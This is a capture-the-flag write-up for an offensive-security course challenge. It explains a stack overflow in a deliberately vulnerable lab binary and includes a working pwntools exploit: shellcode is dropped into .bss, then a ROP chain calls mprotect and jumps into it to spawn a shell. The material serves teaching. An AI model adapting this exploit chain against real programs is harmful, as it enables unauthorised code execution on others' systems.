# Forge

**Category:** pwn / ROP-to-mprotect + shellcode · **Course:** Offensive Security (PoliTo)

## Challenge

The binary reads attacker-supplied bytes into a fixed `.bss` buffer (`shellcode[0x400]`) before the vulnerable function even runs, then separately overflows a 64-byte stack buffer.

## Vulnerability

Classic NX bypass exercise: `.bss` is writable but not executable, so shellcode dropped there can't run directly. The overflow gives ROP control, and the binary conveniently keeps `mprotect` linked (via a compiler-preserved reference) and ships `pop rdi/rsi/rdx; ret` gadgets to call it.

## Exploitation

1. Send shellcode (`shellcraft.sh()`), which lands at the known `.bss` address `elf.sym.shellcode`.
2. Overflow the stack buffer with a ROP chain calling `mprotect(page_of(shellcode), 0x1000, 7)` (`PROT_READ|WRITE|EXEC`).
3. Chain straight into the now-executable shellcode address.

As in `solve.py`:

```python
offset_rip = 72
shellcode  = elf.sym.shellcode
page       = shellcode & ~0xfff

# stage 1 — drop shellcode into .bss
p.send(asm(shellcraft.sh()).ljust(0x400, b"\x00"))

# stage 2 — ROP mprotect(page, 0x1000, 7), then jump into the shellcode
payload = flat(
    b"A" * offset_rip,
    p64(elf.sym.pop_rdi_ret), p64(page),
    p64(elf.sym.pop_rsi_ret), p64(0x1000),
    p64(elf.sym.pop_rdx_ret), p64(7),
    p64(elf.plt.mprotect),
    p64(shellcode),
)
```

## Files

- `main.c` — challenge source
- `Makefile` — build recipe (`-fno-stack-protector -no-pie`: no canary, fixed load address)
- `forge` — compiled challenge binary
- `solve.py` — working exploit (pwntools)

## Flag

`offsec{...redacted...}` — captured against the remote instance; redacted here per standard write-up etiquette.
